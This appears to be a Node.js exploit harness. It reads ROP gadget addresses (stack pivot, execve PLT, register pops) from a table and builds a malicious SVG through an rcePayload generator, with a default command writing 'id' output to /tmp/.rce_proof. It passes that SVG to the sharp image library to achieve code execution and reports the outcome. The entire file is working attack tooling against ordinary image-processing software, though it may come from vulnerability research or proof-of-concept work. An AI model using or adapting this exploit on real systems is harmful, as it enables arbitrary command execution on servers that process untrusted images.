import fs from 'node:fs';
import path from 'node:path';
import { createRequire } from 'node:module';
import { rcePayload } from './genlib.mjs';
const require = createRequire(import.meta.url);

const cfg = JSON.parse(process.argv[2]);
const sharp = require('sharp');
const G = JSON.parse(fs.readFileSync(cfg.gtable, 'utf8'));
const src = G.resolved && Object.keys(G.resolved).length ? G.resolved : G;
const t = {};
for (const k of ['POP_RDI','POP_RAX','POP_RSI','POP_RDX','STOSQ_RET','EXECVE_PLT','SCRATCH','PIVOT_LOAD','PIVOT_STACK']) {
  t[k] = typeof src[k] === 'string' ? parseInt(src[k].replace(/^0x/i,''),16) : src[k];
}
t.SLACK = 'SLACK' in src ? (typeof src.SLACK === 'string' ? parseInt(src.SLACK,16) : src.SLACK) : 6;

const svg = rcePayload(cfg.cmd || 'id>/tmp/.rce_proof', cfg.pb, t);
const buf = Buffer.from(svg, 'utf8');
const t0 = Date.now();
sharp(buf, { limitInputPixels: 268402689, sequentialRead: cfg.seq === undefined ? false : !!cfg.seq })
  .timeout({ seconds: 10 })
  .rotate()
  .resize(cfg.w || 64, undefined, { withoutEnlargement: true })
  .jpeg({ quality: 80 })
  .toBuffer()
  .then((out) => {
    console.log('CHILD_RESULT ' + JSON.stringify({ status: 'OK', outLen: out.length, dt: Date.now()-t0 }));
    process.exit(0);
  })
  .catch((e) => {
    console.log('CHILD_RESULT ' + JSON.stringify({ status: 'ERR', msg: String(e && e.message || e).slice(0,160), dt: Date.now()-t0 }));
    process.exit(1);
  });
